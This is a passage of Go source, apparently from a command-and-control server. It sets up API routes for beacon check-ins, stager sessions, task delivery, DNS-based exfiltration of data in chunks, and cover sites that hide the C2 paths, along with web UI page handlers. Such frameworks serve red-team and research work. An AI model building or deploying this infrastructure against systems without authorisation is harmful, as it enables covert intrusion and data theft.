	operatorRouter.Handle("/http/profiles/{name}", operatorWrite(http.HandlerFunc(api.handleDeleteHTTPProfile))).Methods("DELETE")
	// Cover site attached to a profile: a static front served for paths that do
	// not match the profile's C2 URIs.
	operatorRouter.HandleFunc("/http/profiles/{name}/site", api.handleGetHTTPProfileSite).Methods("GET")
	operatorRouter.Handle("/http/profiles/{name}/site", operatorWrite(http.HandlerFunc(api.handleSaveHTTPProfileSite))).Methods("POST")
	operatorRouter.Handle("/http/profiles/{name}/site", operatorWrite(http.HandlerFunc(api.handleDeleteHTTPProfileSite))).Methods("DELETE")
	operatorRouter.Handle("/http/transport", operatorWrite(http.HandlerFunc(api.handlePushTransportUpdate))).Methods("POST")

	// Stager session endpoints
	operatorRouter.HandleFunc("/stager/sessions", api.handleListStagerSessions).Methods("GET")
	operatorRouter.HandleFunc("/stager/sessions/{id}", api.handleGetStagerSession).Methods("GET")
	operatorRouter.Handle("/stager/sessions/{id}", operatorWrite(http.HandlerFunc(api.handleDeleteStagerSession))).Methods("DELETE")
	operatorRouter.Handle("/stager/sessions/{id}/status", operatorWrite(http.HandlerFunc(api.handleUpdateStagerSessionStatus))).Methods("PATCH")

	// Exfil transfer management endpoints
	operatorRouter.Handle("/exfil/transfers/{id}", operatorWrite(http.HandlerFunc(api.handleDeleteExfilTransfer))).Methods("DELETE")
	operatorRouter.Handle("/exfil/transfers/{id}/status", operatorWrite(http.HandlerFunc(api.handleUpdateExfilTransferStatus))).Methods("PATCH")

	// Task management endpoints
	operatorRouter.Handle("/tasks/{id}/status", operatorWrite(http.HandlerFunc(api.handleUpdateTaskStatus))).Methods("PATCH")

	// Bulk operation endpoints
	operatorRouter.Handle("/tasks/bulk", operatorWrite(http.HandlerFunc(api.handleBulkTaskAction))).Methods("POST")

	// Log viewing endpoints
	operatorRouter.HandleFunc("/logs", api.handleGetLogs).Methods("GET")
	operatorRouter.HandleFunc("/logs/files", api.handleListLogFiles).Methods("GET")

	// Infrastructure map endpoint
	operatorRouter.HandleFunc("/infrastructure", api.handleGetInfrastructure).Methods("GET")

	// Listener management: a DNS server is a listener that answers DNS and serves the
	// HTTP profiles assigned to it.
	operatorRouter.HandleFunc("/listeners/{id}", api.handleGetListener).Methods("GET")
	operatorRouter.HandleFunc("/http/assignments", api.handleListHTTPProfileAssignments).Methods("GET")
	operatorRouter.HandleFunc("/wraith-configs", api.handleListWraithConfigs).Methods("GET")
	operatorRouter.Handle("/listeners/{id}/http-profiles", operatorWrite(http.HandlerFunc(api.handleAssignHTTPProfile))).Methods("POST")
	operatorRouter.Handle("/listeners/{id}/http-profiles/{name}", operatorWrite(http.HandlerFunc(api.handleUnassignHTTPProfile))).Methods("DELETE")

	// DNS server endpoints (API key auth required) - with high rate limits
	dnsRouter := router.PathPrefix("/api/dns-server").Subrouter()
	dnsRouter.Use(api.rateLimitMiddleware(api.dnsLimiter))
	dnsRouter.Use(api.dnsServerAuthMiddleware)

	dnsRouter.HandleFunc("/register", api.handleDNSServerRegistration).Methods("POST")
	dnsRouter.HandleFunc("/http-profiles", api.handleFetchAssignedHTTPProfiles).Methods("GET")
	dnsRouter.HandleFunc("/http-profile-site", api.handleFetchHTTPProfileSite).Methods("GET")
	dnsRouter.HandleFunc("/checkin", api.handleDNSServerCheckin).Methods("POST")
	dnsRouter.HandleFunc("/beacon", api.handleBeaconReport).Methods("POST")
	dnsRouter.HandleFunc("/bootstrap", api.handleBootstrapProfile).Methods("GET")
	dnsRouter.HandleFunc("/beacon-status", api.handleBeaconStatusUpdate).Methods("POST")
	dnsRouter.HandleFunc("/logs", api.handleDNSServerLogs).Methods("POST")
	dnsRouter.HandleFunc("/result", api.handleSubmitResult).Methods("POST")
	dnsRouter.HandleFunc("/result/complete", api.handleResultComplete).Methods("POST")
	dnsRouter.HandleFunc("/exfil/chunk", api.handleSubmitExfilChunk).Methods("POST")
	dnsRouter.HandleFunc("/exfil/chunk/tagged", api.handleSubmitExfilChunkByTag).Methods("POST")
	dnsRouter.HandleFunc("/exfil/tag", api.handleRegisterExfilTag).Methods("POST")
	dnsRouter.HandleFunc("/exfil/complete/tagged", api.handleExfilCompleteByTag).Methods("POST")
	dnsRouter.HandleFunc("/exfil/complete", api.handleExfilComplete).Methods("POST")
	dnsRouter.HandleFunc("/progress", api.handleSubmitProgress).Methods("POST")
	dnsRouter.HandleFunc("/tasks", api.handleGetTasksForDNSServer).Methods("GET")
	dnsRouter.HandleFunc("/tasks/delivered", api.handleMarkTaskDelivered).Methods("POST")
	dnsRouter.HandleFunc("/task-statuses", api.handleGetTaskStatusesForDNSServer).Methods("GET")
	dnsRouter.HandleFunc("/beacons", api.handleGetBeaconsForDNSServer).Methods("GET")

	// Stager protocol endpoints (called by DNS servers on behalf of stagers)
	dnsRouter.HandleFunc("/stager/init", api.handleStagerInit).Methods("POST")
	dnsRouter.HandleFunc("/stager/chunk", api.handleStagerChunk).Methods("POST")
	dnsRouter.HandleFunc("/stager/contact", api.handleStagerContact).Methods("POST")
	dnsRouter.HandleFunc("/stager/progress", api.handleStagerProgress).Methods("POST")

	// Missing chunk recovery endpoint
	dnsRouter.HandleFunc("/missing-chunks", api.handleMissingChunks).Methods("POST")

	// Health check endpoint (no auth)
	router.HandleFunc("/health", func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		w.Write([]byte("OK"))
	}).Methods("GET")
}

// Web UI Handlers

func (api *APIServer) handleRoot(w http.ResponseWriter, r *http.Request) {
	http.Redirect(w, r, "/login", http.StatusSeeOther)
}

func serveNoCache(w http.ResponseWriter, r *http.Request, path string) {
	w.Header().Set("Cache-Control", "no-store")
	http.ServeFile(w, r, path)
}

func (api *APIServer) handleLoginPage(w http.ResponseWriter, r *http.Request) {
	serveNoCache(w, r, filepath.Join(api.config.WebRoot, "login.html"))
}

func (api *APIServer) handleDashboardPage(w http.ResponseWriter, r *http.Request) {
	serveNoCache(w, r, filepath.Join(api.config.WebRoot, "dashboard.html"))
}

func (api *APIServer) handleBeaconPage(w http.ResponseWriter, r *http.Request) {
	serveNoCache(w, r, filepath.Join(api.config.WebRoot, "beacon.html"))
}

// handleListenersPage serves the listener list. A DNS server is a listener: it answers
// DNS and serves whatever HTTP profiles are assigned to it.
func (api *APIServer) handleListenersPage(w http.ResponseWriter, r *http.Request) {
	serveNoCache(w, r, filepath.Join(api.config.WebRoot, "listeners.html"))
}

// handleListenerPage serves one listener's management view.
func (api *APIServer) handleListenerPage(w http.ResponseWriter, r *http.Request) {
	serveNoCache(w, r, filepath.Join(api.config.WebRoot, "listener.html"))
}

func (api *APIServer) handleSettingsPage(w http.ResponseWriter, r *http.Request) {
	serveNoCache(w, r, filepath.Join(api.config.WebRoot, "settings.html"))
}

func (api *APIServer) handleTasksPage(w http.ResponseWriter, r *http.Request) {
	serveNoCache(w, r, filepath.Join(api.config.WebRoot, "tasks.html"))
}

func (api *APIServer) handleExfilsPage(w http.ResponseWriter, r *http.Request) {
	serveNoCache(w, r, filepath.Join(api.config.WebRoot, "exfils.html"))
}

func (api *APIServer) handleLogsPage(w http.ResponseWriter, r *http.Request) {
	serveNoCache(w, r, filepath.Join(api.config.WebRoot, "logs.html"))
}

func (api *APIServer) handleReportPage(w http.ResponseWriter, r *http.Request) {
	serveNoCache(w, r, filepath.Join(api.config.WebRoot, "report.html"))
}
